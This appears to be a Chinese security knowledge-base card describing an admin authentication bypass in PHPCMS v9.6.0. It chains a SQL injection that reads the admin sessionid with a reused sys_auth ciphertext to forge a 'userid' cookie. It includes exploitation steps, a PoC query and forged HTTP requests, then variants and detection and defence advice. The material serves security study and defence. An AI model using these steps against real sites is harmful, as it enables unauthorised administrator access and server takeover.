---
id: web-generic-auth-phpcms-admin-session-cookie-forge
title: PHPCMS v9.6.0 管理员 Cookie 伪造进后台：SQL 注入读 v9_session 的 PHPSESSID + 复用加密 siteid 密文伪造 userid Cookie 过 check_admin
type: scenario
domain: web
path: web/generic/auth/cookie
technique: phpcms-admin-session-cookie-forge
tags:
- php
- phpcms
- auth
- cookie
- session
- session-forge
- sqli
- phpsessid
- cms
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1297
  verified_at: '2026-12-15T07:53:57+08:00'
  notes: 已对照原文核对：v9_session 表 userid=1、check_admin 要求 cookie userid 与 SESSION userid 相等、复用 wap siteid 密文为 userid Cookie 的拼装过程与原文及图 21/22 一致；原文未给完整 HTTP 请求，未实测；未设版本
url: /docs/web/generic/auth/cookie/web-generic-auth-phpcms-admin-session-cookie-forge/
draft: false
kb_aliases:
- PHPCMS 后台 cookie 伪造
- PHPCMS 管理员 cookie
- v9_session 注入拿 sessionid
- PHPCMS PHPSESSID 管理员
- check_admin 绕过
- userid cookie sys_auth
- PHPCMS 伪造管理员身份
---

## 一句话结论

PHPCMS 把会话存进数据库表 `v9_session`（字段含 `sessionid`、`userid`、`ip`），管理员在线时 `userid=1`；用 v9.6.0 的 down.php SQL 注入读出该管理员的 `sessionid` 填进 `PHPSESSID` 后，还差一个 `userid` Cookie —— `admin::check_admin()` 要求 `param::get_cookie('userid') == $_SESSION['userid']` 且 `$_SESSION['userid']`/`$_SESSION['roleid']` 非空。该 Cookie 需要 `sys_auth` 加密过的「1」，可把 `wap/index.php?siteid=1` 返回的 `Set-Cookie` 密文（同一默认 auth_key 加密的 "1"）直接复用为 `userid` Cookie 值，从而无口令通过后台鉴权进入管理后台（再借后台功能 getshell）。

## 原理

- **会话在数据库**：PHPCMS 自建 `v9_session` 表保存会话（`sessionid`、`userid`、`ip` 等，图 21）。管理员登录后对应行的 `userid` 被设为 `1`，注销则变回 `0` —— 这也是该手法的鸡肋处：管理员一旦注销，旧 sessionid 的 `userid=0` 就失效了。
- **只带 PHPSESSID 还不够**：把 `PHPSESSID=<sessionid>` 加入 Cookie 访问后台，程序仍停在 `admin` 类 `__construct` 的 `self::check_admin()`（图 22）：
  `$userid = param::get_cookie('userid'); if(!isset($_SESSION['userid']) || !isset($_SESSION['roleid']) || !$_SESSION['userid'] || !$_SESSION['roleid'] || $userid != $_SESSION['userid']) showmessage('admin_login', '?m=admin&c=index&a=login');`
  即除了会话里的 `userid`/`roleid` 非空外，还必须让 Cookie 里的 `userid` 经 `param::get_cookie` 解密后与 `$_SESSION['userid']`（管理员为 1）相等。
- **Cookie `userid` 的密文怎么来**：`param::get_cookie('userid')` 会对 `$_COOKIE[<cookie_pre>.'userid']` 做 `sys_auth(...,'DECODE')`，其默认 key 就是系统 `auth_key`。无需知道 auth_key：`wap/index.php::__construct` 会 `param::set_cookie('siteid', $_GET['siteid'])`，而 `param::set_cookie` 内部是 `sys_auth($value, 'ENCODE')`；请求 `siteid=1` 拿到的 `Set-Cookie: <cookie_pre>siteid=<密文>` 解密结果正是 "1"，与管理员 `userid=1` 匹配，可原样把它作为 `userid` Cookie 的值提交（图 16 的「漏洞链第一步」响应包 Set-Cookie）。
- **为什么成立**：系统用同一个可逆的 `sys_auth`（默认 auth_key）加密各种 cookie，密文可跨 cookie 名复用；`check_admin` 只校验「cookie userid == session userid」，没有把 Cookie 值与当前用户口令/会话绑定。对比正常登录数据包逐项删 cookie 可定位这个缺失的 `userid` 字段（原文的调试思路）。
- **后续**：进入后台后可按 PHPCMS 常规后台 getshell 路径（模板/缓存写 PHP 等）进一步控制服务器。

## 触发条件

- 目标为 PHPCMS v9.6.0 且存在 down.php SQL 注入（见关联卡）可读 `v9_session` 等表。
- 管理员当前处于登录在线状态（`v9_session.userid=1`）；管理员已注销（userid=0）则失效。
- 攻击者可访问 `wap/index.php`（获得加密的 "1"）或已知 auth_key 可自行 sys_auth 构造；`admin` 模块后台入口可访问。
- 需知道 `<cookie_pre>` 前缀（可从 `caches/configs/system.php` 泄露/报错/默认配置获取）。

## 利用步骤

1. 通过 down.php SQL 注入读 `v9_session`：`select sessionid,userid,ip from v9_session`，取 `userid=1` 的行得到管理员 `sessionid`（图 21）。
2. 取加密 "1"：`GET /index.php?m=wap&c=index&a=init&siteid=1`，从响应 `Set-Cookie: <cookie_pre>siteid=<密文>` 拿到密文（WAP 关闭也不影响 Set-Cookie，图 18）。
3. 构造 Cookie：`PHPSESSID=<sessionid>` 加 `<cookie_pre>userid=<第2步密文>`。
4. 带上 Cookie 访问后台 `/index.php?m=admin&c=index` —— `check_admin` 中 `$_SESSION['userid']`/`roleid` 来自会话、cookie `userid` 解码为 1 与之一致，通过鉴权进入后台。
5. 若被踢回登录页：确认管理员未注销（`v9_session.userid` 仍为 1）、`cookie_pre` 前缀正确、userid 密文解出的值确为 1；可用正常 admin 登录数据包逐项删 cookie 对比复现。
6. 进入后台后按后台功能（模板编辑/缓存写入/上传等）getshell；注意管理员注销后该会话即失效。

## PoC

```sql
-- 1) 经 down.php SQL 注入读管理员会话（updatexml 报错/盲注皆可）
select sessionid,userid,ip from v9_session where userid=1;
-- 例：9t9mrk25ak5sb9v60nc255ql11 | 1 | 127.0.0.1
```

```text
# 2) 取 sys_auth 加密的 "1"（siteid=1）
GET /index.php?m=wap&c=index&a=init&siteid=1 HTTP/1.1
Host: target
→ Set-Cookie: <cookie_pre>siteid=<CIPHER_OF_1>

# 3) 伪造管理员 Cookie 访问后台
GET /index.php?m=admin&c=index HTTP/1.1
Host: target
Cookie: PHPSESSID=<v9_session.sessionid(userid=1)>; <cookie_pre>userid=<CIPHER_OF_1>
```

说明：原文演示的是 DB 查出 `sessionid` 并把「第一步 Set-Cookie 的密文」补进 cookie 的流程，未给出完整 HTTP 请求；上例为按原文要点整理，`<cookie_pre>` 与密文按实际响应替换。

## 变体与关联

- 前置 SQL 注入（本链来源）：[[web-generic-sqli-phpcms960-down-ak-parse-str]]（down.php a_k 解密 + parse_str 变量覆盖）。
- 通用手法对照：[[web-generic-auth-db-session-table-cookie-login]]（拖 session 表复用高权限 session 值作 Cookie 的通用模式；本卡差异是 PHPCMS 还需额外 `userid` Cookie 且其密文可用站内加密接口生成）。
- 同 CMS 的 a_k 链后续利用：[[web-php-file-inclusion-phpcms961-down-ak-arbitrary-file-read-bypass]]（v9.6.1 任意文件读取，读 system.php 取 auth_key）。
- 后台 getshell 关联：[[web-php-rce-phpcms-block-template-cache-write-include]]。
- 变体：已知 auth_key 时直接用 `sys_auth('1','ENCODE')` 生成 userid Cookie；`cookie_pre` 未知时先读 `caches/configs/system.php`（文件读取/报错泄露）；管理员注销前抢时间窗口。

## 检测与防御

- 检测：`v9_session` 表被 SQL 注入读取的迹象（报错日志、异常慢查询）；同一 sessionid 从与 `v9_session.ip` 不同的来源使用；带 `PHPSESSID` 但缺少正常登录流程的 admin 访问；Cookie 中 `userid` 密文与 `siteid` 密文出现重复值。
- 防御：修复 down.php SQL 注入（v9.6.1 的 `intval`/`safe_replace`）并做参数化查询；会话 ID 绑定 IP/UA 并在敏感操作时重新校验；后台登录后轮换 sessionid、管理员注销立即清空会话表行；`sys_auth` 加密与身份凭证分离（用 HMAC/带上下文签名，避免密文跨 cookie 复用）；<cookie_pre> 与 auth_key 保密。
